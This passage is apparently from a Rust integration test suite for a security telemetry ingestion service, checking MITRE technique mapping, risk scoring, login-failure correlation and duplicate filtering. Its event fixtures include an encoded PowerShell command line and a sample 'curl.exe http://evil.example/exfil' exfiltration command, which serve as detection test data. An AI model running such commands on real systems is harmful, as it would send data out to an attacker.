    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::with_native_flags(
            bridge_pool,
            settings.ingestion.use_native_mitre,
            settings.ingestion.use_native_risk,
        )),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    let ps_event = json!({
        "event_id": 4688,
        "record_id": 100,
        "channel": "Security",
        "device_id": "DEV-NR",
        "process_name": "powershell.exe",
        "command_line": "powershell.exe -EncodedCommand SQBFAFgA"
    });

    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-NR")
                .header("x-sensor-token", "st-tok-nr")
                .body(Body::from(ps_event.to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::CREATED);
    assert_eq!(store.events.lock().unwrap().len(), 1);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(summaries.len(), 1);
        assert_eq!(summaries[0].mitre_technique_id.as_deref(), Some("T1059.001"));
        assert_eq!(summaries[0].risk_score, 50);
        assert_eq!(summaries[0].severity, "High");
        assert_eq!(summaries[0].triage_level, "MEDIUM");
    }

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn native_correlator_toggle_defaults_false_and_correlates_when_enabled() {
    let default_settings = Settings::from_map(&HashMap::new()).unwrap();
    assert!(!default_settings.ingestion.enable_analytics_bridge);
    assert!(!default_settings.ingestion.use_native_mitre);
    assert!(!default_settings.ingestion.use_native_risk);
    assert!(!default_settings.ingestion.use_native_correlator);

    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-NC", DeviceTrustStatus::Authorized, "st-tok-nc");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_MITRE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_RISK".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_CORRELATOR".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();
    assert!(settings.ingestion.use_native_correlator);

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::with_native_options(
            bridge_pool,
            settings.ingestion.use_native_mitre,
            settings.ingestion.use_native_risk,
            settings.ingestion.use_native_correlator,
        )),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    for rec_id in 1..=3 {
        let ev = json!({
            "event_id": 4625,
            "record_id": rec_id,
            "channel": "Security",
            "device_id": "DEV-NC",
            "username": "alice"
        });
        let resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/events")
                    .header("content-type", "application/json")
                    .header("x-device-id", "DEV-NC")
                    .header("x-sensor-token", "st-tok-nc")
                    .body(Body::from(ev.to_string()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::CREATED);
    }
    assert_eq!(store.events.lock().unwrap().len(), 3);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(summaries.len(), 3);
        assert_eq!(summaries[0].correlation_bonus_points, 0);
        assert_eq!(summaries[1].correlation_bonus_points, 0);
        assert_eq!(summaries[2].correlation_bonus_points, 15);
        assert_eq!(summaries[2].risk_score, 35);
        assert_eq!(summaries[2].severity, "Medium");
        assert_eq!(summaries[2].triage_level, "MEDIUM");
    }

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn native_cyberdna_toggle_defaults_false_and_runs_full_native_pipeline() {
    let default_settings = Settings::from_map(&HashMap::new()).unwrap();
    assert!(!default_settings.ingestion.enable_analytics_bridge);
    assert!(!default_settings.ingestion.use_native_mitre);
    assert!(!default_settings.ingestion.use_native_risk);
    assert!(!default_settings.ingestion.use_native_correlator);
    assert!(!default_settings.ingestion.use_native_cyberdna);

    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-CDNA", DeviceTrustStatus::Authorized, "st-tok-cdna");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_MITRE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_RISK".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_CORRELATOR".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_CYBERDNA".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();
    assert!(settings.ingestion.use_native_cyberdna);

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::with_all_native_options(
            bridge_pool,
            settings.ingestion.use_native_mitre,
            settings.ingestion.use_native_risk,
            settings.ingestion.use_native_correlator,
            settings.ingestion.use_native_cyberdna,
        )),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    let ev = json!({
        "event_id": 4688,
        "record_id": 201,
        "channel": "Security",
        "device_id": "DEV-CDNA",
        "process_name": "powershell.exe",
        "command_line": "powershell.exe -EncodedCommand SQBFAFgA"
    });
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-CDNA")
                .header("x-sensor-token", "st-tok-cdna")
                .body(Body::from(ev.to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::CREATED);
    assert_eq!(store.events.lock().unwrap().len(), 1);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(summaries.len(), 1);
        assert_eq!(summaries[0].mitre_technique_id.as_deref(), Some("T1059.001"));
        assert_eq!(summaries[0].risk_score, 50);
        assert_eq!(summaries[0].severity, "High");
        assert_eq!(summaries[0].triage_level, "MEDIUM");
    }

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn malformed_event_timestamp_returns_bad_request() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-TS", DeviceTrustStatus::Authorized, "st-tok-ts");
    let settings = Settings::from_map(&HashMap::new()).unwrap();
    let (app, supervisor) = build_ingestion_app(store, settings);

    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-TS")
                .header("x-sensor-token", "st-tok-ts")
                .body(Body::from(
                    json!({
                        "event_id": 4688,
                        "record_id": 10,
                        "channel": "Security",
                        "timestamp": "not-a-valid-timestamp"
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn partial_duplicate_batch_evaluates_only_newly_ingested_events() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-PDUP", DeviceTrustStatus::Authorized, "st-tok-pdup");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_MITRE".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::with_all_native_options(
            bridge_pool,
            true,
            false,
            false,
            false,
        )),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    // First, ingest record_id 501 individually
    let r1 = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-PDUP")
                .header("x-sensor-token", "st-tok-pdup")
                .body(Body::from(
                    json!({
                        "event_id": 4688,
                        "record_id": 501,
                        "channel": "Security",
                        "process_name": "whoami.exe",
                        "command_line": "whoami"
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(r1.status(), StatusCode::CREATED);
    assert_eq!(observed.lock().unwrap().len(), 1);
    observed.lock().unwrap().clear();

    // Now send a batch containing record_id 501 (duplicate) and record_id 502 (new)
    let r2 = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-PDUP")
                .header("x-sensor-token", "st-tok-pdup")
                .body(Body::from(
                    json!({
                        "batch_id": "batch-partial-dup",
                        "device_id": "DEV-PDUP",
                        "transport": "DIRECT",
                        "events": [
                            {
                                "event_id": 4688,
                                "record_id": 501,
                                "channel": "Security",
                                "device_id": "DEV-PDUP",
                                "process_name": "whoami.exe",
                                "command_line": "whoami"
                            },
                            {
                                "event_id": 4688,
                                "record_id": 502,
                                "channel": "Security",
                                "device_id": "DEV-PDUP",
                                "process_name": "powershell.exe",
                                "command_line": "powershell.exe -EncodedCommand SQBFAFgA"
                            }
                        ]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(r2.status(), StatusCode::CREATED);
    let body_bytes = r2.into_body().collect().await.unwrap().to_bytes();
    let body_json: Value = serde_json::from_slice(&body_bytes).unwrap();
    assert_eq!(body_json["processed_events"], 1);
    assert_eq!(body_json["duplicate_events"], 1);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(
            summaries.len(),
            1,
            "only the newly ingested event (502) should be evaluated"
        );
        assert_eq!(summaries[0].mitre_technique_id.as_deref(), Some("T1059.001"));
    }

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn evaluator_forwards_parent_process_from_raw_payload() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-PAR", DeviceTrustStatus::Authorized, "st-tok-par");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_MITRE".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::with_all_native_options(
            bridge_pool,
            true,
            false,
            false,
            false,
        )),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    let r = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-PAR")
                .header("x-sensor-token", "st-tok-par")
                .body(Body::from(
                    json!({
                        "event_id": 4688,
                        "record_id": 701,
                        "channel": "Security",
                        "device_id": "DEV-PAR",
                        "process_name": "curl.exe",
                        "parent_process": "winword.exe",
                        "command_line": "curl.exe http://evil.example/exfil",
                        "details": {
                            "bytes_sent": 10000000,
                            "destination_port": 4444
                        }
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(r.status(), StatusCode::CREATED);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(summaries.len(), 1);
        assert_eq!(summaries[0].mitre_technique_id.as_deref(), Some("T1041"));
    }

    drop(app);
    supervisor.shutdown().await;
}
